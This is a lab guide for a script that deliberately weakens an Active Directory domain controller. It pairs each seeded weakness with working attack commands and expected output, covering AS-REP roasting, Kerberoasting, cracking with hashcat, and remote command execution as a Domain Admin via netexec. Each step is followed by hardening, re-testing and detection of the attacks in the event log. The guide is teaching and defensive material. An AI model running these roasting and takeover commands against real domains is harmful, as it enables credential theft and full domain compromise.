# 🏢 Active Directory — deharden → exploit → harden

This guide walks through the Active Directory dehardening script. It turns a Windows Server domain
controller into a small but realistic target for the two classic Kerberos **roasting** attacks, then
shows how to close them. The attacks chain together the way they do in real intrusions:

```text
 no credentials ──AS-REP roasting──▶ jsmith ──Kerberoasting──▶ svc_sql ──Domain Admins──▶ domain owned
```

- 🧪 **Seeded by the script** — the exact artifact you can test (a user, an attribute, a policy).
- 🟠 **Exploit** — concrete commands *and the result you should see*.
- 🟢 **Harden** — the fix.
- ✅ **Re-test** — run the same attack again and confirm it now fails.

- **Script:** [`scripts/active-directory/Deharden-ActiveDirectory.ps1`](../scripts/active-directory/Deharden-ActiveDirectory.ps1) (PowerShell)
- **New to the lab?** Read [lab-setup.md](lab-setup.md) first.

> [!WARNING]
> This script weakens a **whole domain** on purpose. Run it **only** on a lab DC in an isolated
> network, with a **fresh snapshot**. To recover a safe state, restore the snapshot or run the script
> with `-Undo`.

## Why not a random vulnerable-AD generator?

Random generators create a different domain on every run, so a guide cannot name the vulnerable
accounts and a teacher cannot grade against a known answer. This script is **deterministic**: every
run creates the same accounts with the same passwords. It also sets the encryption types explicitly,
so the attacks behave the same on a fully patched 2026 DC (see the RC4 note below).

## How to run the script

You need a Windows Server 2019 VM (2022 or 2025 should work too) with a **fixed IP**. If it is not a
domain controller yet, the script can promote it for you:

```powershell
# PowerShell AS ADMINISTRATOR
Set-ExecutionPolicy -Scope Process Bypass -Force

# Step A (once): create the forest. The server REBOOTS at the end.
.\Deharden-ActiveDirectory.ps1 -NewForest lab.local      # asks for a DSRM password
# .\Deharden-ActiveDirectory.ps1 -NewForest lab.local -DsrmPassword 'Lab-Dsrm-2026!'   # unattended

# Step B: log in again as LAB\Administrator and seed the weaknesses
Set-ExecutionPolicy -Scope Process Bypass -Force
.\Deharden-ActiveDirectory.ps1                           # type DEHARDEN to confirm
# .\Deharden-ActiveDirectory.ps1 -Force                  # unattended

# Clean up later (removes the seeded users, restores the audit policy)
.\Deharden-ActiveDirectory.ps1 -Undo
```

> [!TIP]
> Take a snapshot **after step A** (a clean DC) and run step B on top of it. Restoring that snapshot
> is the fastest way to start again.

- **Backup:** `C:\deharden-backups-<date>\auditpol-BEFORE.csv` · **Log:** `C:\deharden-lab.log`
- **What `-Undo` does:** deletes the six accounts listed below and restores the audit policy from the
  oldest `auditpol-BEFORE.csv` it finds (if there is none, it turns 4768 / 4769 auditing back on). It
  does not demote the DC: restore the snapshot taken before step A for that.
- **Accounts it creates** (parameters `-AsrepUser`, `-AsrepPass`, `-ServiceUser`, `-ServicePass`
  let you rename them):

| Account | Password | Weakness |
| --- | --- | --- |
| `jsmith` | `Butterfly1` | does not require Kerberos pre-authentication |
| `svc_sql` | `Passw0rd` | SPN `MSSQLSvc/sql01.<domain>:1433`, RC4 allowed, member of **Domain Admins** |
| `mjones`, `alee`, `dbrown`, `kwilson` | 32 random characters | none (decoys for the user list) |

Both weak passwords **meet the default domain policy** (7+ characters with complexity) and both are
in `rockyou.txt`. That is the lesson: a "compliant" password is not an uncrackable one.

> [!NOTE]
> **RC4 and the 2026 Kerberos updates.** Since the April / July 2026 updates for CVE-2026-20833
> ([KB5073381](https://support.microsoft.com/en-us/kb/5073381)), a DC treats accounts with an empty
> `msDS-SupportedEncryptionTypes` as **AES only**. The script sets `0x24` (RC4 tickets with AES
> session keys) on the two target accounts, the per-account exception Microsoft documents for legacy
> services, so the hashes come back as RC4 (`$23$`) on any patch level.

## Attacker box prerequisites

The 🟠 commands run from the attacker VM (e.g. Kali): `impacket` (`impacket-GetNPUsers`,
`impacket-GetUserSPNs`), `hashcat`, `netexec` (`nxc`) and the wordlist. On other distros the impacket
tools are called `GetNPUsers.py` and `GetUserSPNs.py`.

```bash
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz
export DC=192.168.56.50        # <-- the DC's IP (ipconfig on the DC)
export DOM=lab.local           # <-- the domain you created
# Kerberos fails with KRB_AP_ERR_SKEW if the clocks differ by more than 5 minutes:
sudo ntpdate $DC               # package ntpsec-ntpdate on Kali
```

> [!TIP]
> If `hashcat` reports **no devices** (common inside a VM), install a CPU OpenCL runtime once:
> `sudo apt install pocl-opencl-icd`. `john` works without it.

> [!NOTE]
> **Non-English Windows.** On a Spanish install the built-in accounts are `Administrador` and
> `Invitado`, and Domain Admins is `Admins. del dominio`. The script works by SID, and this guide uses
> the SID (`<domain SID>-512`) where a group name would otherwise break.

---

## 1. Discover the domain users

- 🧪 **Seeded:** four ordinary users plus `jsmith` and `svc_sql`.
- 🟠 **Exploit:** an attacker usually builds a list of likely user names from the company website,
  LinkedIn or e-mail addresses. For the lab, use this one:
  ```bash
  printf '%s\n' administrator guest mjones alee jsmith dbrown kwilson svc_sql > users.txt
  ```
- 🟢 **Harden:** user names are not secret, so the defence is in the next rows: no account may leak
  crackable material to someone who only knows its name.
- ✅ **Re-test:** nothing to re-test here. Keep `users.txt`: the re-test of row 2 uses it.

## 2. No Kerberos pre-authentication → AS-REP roasting ⭐

Without pre-authentication the DC answers **anyone** who sends an AS-REQ for that user, and part of
the answer is encrypted with the user's password. No credentials are needed.

- 🧪 **Seeded:** `jsmith` has `DONT_REQ_PREAUTH` (`Get-ADUser jsmith -Properties DoesNotRequirePreAuth`).
- 🟠 **Exploit:**
  ```bash
  impacket-GetNPUsers $DOM/ -usersfile users.txt -no-pass -dc-ip $DC -format hashcat -outputfile asrep.hash
  #  [-] User mjones doesn't have UF_DONT_REQUIRE_PREAUTH set
  #  $krb5asrep$23$jsmith@LAB.LOCAL:3c1f...
  hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
  #  => $krb5asrep$23$jsmith@LAB.LOCAL:...:Butterfly1
  ```
- 🟢 **Harden:** require pre-authentication, find any other account with the same flag and change the
  exposed password:
  ```powershell
  Get-ADUser -Filter 'DoesNotRequirePreAuth -eq $true' | Select-Object SamAccountName
  Set-ADAccountControl -Identity jsmith -DoesNotRequirePreAuth $false
  Set-ADUser -Identity jsmith -KerberosEncryptionType AES128,AES256
  Set-ADAccountPassword -Identity jsmith -Reset      # a new, long password
  ```
- ✅ **Re-test:** the same `GetNPUsers` command now prints
  `[-] User jsmith doesn't have UF_DONT_REQUIRE_PREAUTH set` and no hash.

## 3. User account with an SPN and a weak password → Kerberoasting ⭐

**Any** authenticated user can ask the DC for a service ticket for any SPN. The ticket is encrypted
with the service account's password, so it can be cracked offline. The credentials from row 2 are
enough.

- 🧪 **Seeded:** `svc_sql` is a normal user account with SPN `MSSQLSvc/sql01.<domain>:1433`, the
  password `Passw0rd`, *password never expires* and RC4 allowed (`msDS-SupportedEncryptionTypes = 0x24`).
- 🟠 **Exploit:**
  ```bash
  impacket-GetUserSPNs $DOM/jsmith:'Butterfly1' -dc-ip $DC -request -outputfile tgs.hash
  #  ServicePrincipalName              Name     MemberOf
  #  MSSQLSvc/sql01.lab.local:1433     svc_sql  CN=Domain Admins,...
  #  $krb5tgs$23$*svc_sql$LAB.LOCAL$lab.local/svc_sql*$...
  hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt
  #  => ...:Passw0rd
  ```
- 🟢 **Harden:** best option, replace the account with a **gMSA** (120-character password that rotates
  by itself). If the service cannot use one, give it **25+ random characters** and **AES only**:
  ```powershell
  Get-ADUser -Filter 'ServicePrincipalName -like "*"' -Properties ServicePrincipalName |
      Select-Object SamAccountName, ServicePrincipalName
  Set-ADUser -Identity svc_sql -KerberosEncryptionType AES128,AES256
  Set-ADAccountPassword -Identity svc_sql -Reset     # 25+ random characters
  ```
  AD rejects a new password that contains the account name (`svc`, `sql`, `jsmith`) when complexity
  is on, so generate a truly random one.
  Kerberoasting itself cannot be switched off: it is how Kerberos works. The fix is to make the
  ticket worthless.
- ✅ **Re-test:** `GetUserSPNs` still returns a ticket, but now it is `$krb5tgs$18$` (AES256,
  hashcat mode `19700`, far slower) and the random password is in no wordlist, so hashcat exhausts
  `rockyou.txt` with no result.

## 4. Service account in Domain Admins → one cracked password owns the domain

- 🧪 **Seeded:** `svc_sql` is a member of **Domain Admins**.
- 🟠 **Exploit:**
  ```bash
  nxc smb $DC -u svc_sql -p 'Passw0rd'
  #  [+] lab.local\svc_sql:Passw0rd (Pwn3d!)
  nxc smb $DC -u svc_sql -p 'Passw0rd' -x whoami     # commands on the DC
  ```
- 🟢 **Harden:** least privilege. A SQL service account needs rights on the SQL server, never on the
  whole domain:
  ```powershell
  Remove-ADGroupMember -Identity "$((Get-ADDomain).DomainSID)-512" -Members svc_sql -Confirm:$false
  ```
- ✅ **Re-test:** with the old password `nxc` returns `STATUS_LOGON_FAILURE` (row 3). With the new
  one it authenticates but no longer shows `(Pwn3d!)`.

## 5. Kerberos auditing off → the roasting leaves no trace

- 🧪 **Seeded:** `auditpol` has *Kerberos Authentication Service* (4768) and *Kerberos Service Ticket
  Operations* (4769) set to **No Auditing**.
- 🟠 **Exploit:** run rows 2 and 3 again and look at the Security log: there are no 4768 / 4769 events
  for the attack.
- 🟢 **Harden:** enable both subcategories. In a real domain do it by GPO (*Default Domain Controllers
  Policy → Advanced Audit Policy Configuration → Account Logon*). For the lab:
  ```powershell
  auditpol /set /subcategory:"{0CCE9242-69AE-11D9-BED3-505054503030}" /success:enable /failure:enable
  auditpol /set /subcategory:"{0CCE9240-69AE-11D9-BED3-505054503030}" /success:enable /failure:enable
  ```
  > Do this row **before** rows 2 and 3 are fixed, then replay the attacks, so there is something to find.
- ✅ **Re-test:** replay the attacks and hunt for them. AS-REP roasting shows up as **4768 with
  pre-authentication type 0**, Kerberoasting as **4769 with ticket encryption 0x17 (RC4)**:
  ```powershell
  Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4768,4769} -MaxEvents 300 | ForEach-Object {
      $d = @{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
      [pscustomobject]@{ Time = $_.TimeCreated; Id = $_.Id; User = $d.TargetUserName
                         Service = $d.ServiceName; Enc = $d.TicketEncryptionType
                         PreAuth = $d.PreAuthType; From = $d.IpAddress }
  } | Where-Object { $_.Enc -eq '0x17' -or $_.PreAuth -eq '0' } | Format-Table -AutoSize
  ```
  Once the accounts are AES only, Kerberoasting produces `0x12` tickets. It can still be spotted as
  one user asking for many service tickets in a short time, or with a *honeypot* SPN account that
  nobody should ever request.

---

## Quick checklist

| # | Weakness | Exploit | Harden |
| --- | --- | --- | --- |
| 2 | `DONT_REQ_PREAUTH` on `jsmith` | `GetNPUsers` + `hashcat -m 18200` | require pre-auth, AES, new password |
| 3 | SPN on a user with a weak password and RC4 | `GetUserSPNs` + `hashcat -m 13100` | gMSA or 25+ random chars, AES only |
| 4 | Service account in Domain Admins | `nxc smb ... (Pwn3d!)` | least privilege |
| 5 | No 4768 / 4769 auditing | attack leaves no trace | audit both, hunt `PreAuthType 0` and `0x17` |

## Suggested loop

Start with row 5 (turn auditing on), then for rows 2 to 4: **exploit → harden → re-run the exact same
attack and confirm it fails.** Restore the clean-DC snapshot (or run `-Undo`) before the next session
so you always start from a known state.

➡️ Other targets: [Windows Server 2019 guide](windows-server-2019.md) · [Windows 11 guide](windows-11.md) · [Ubuntu Desktop guide](ubuntu-desktop.md)
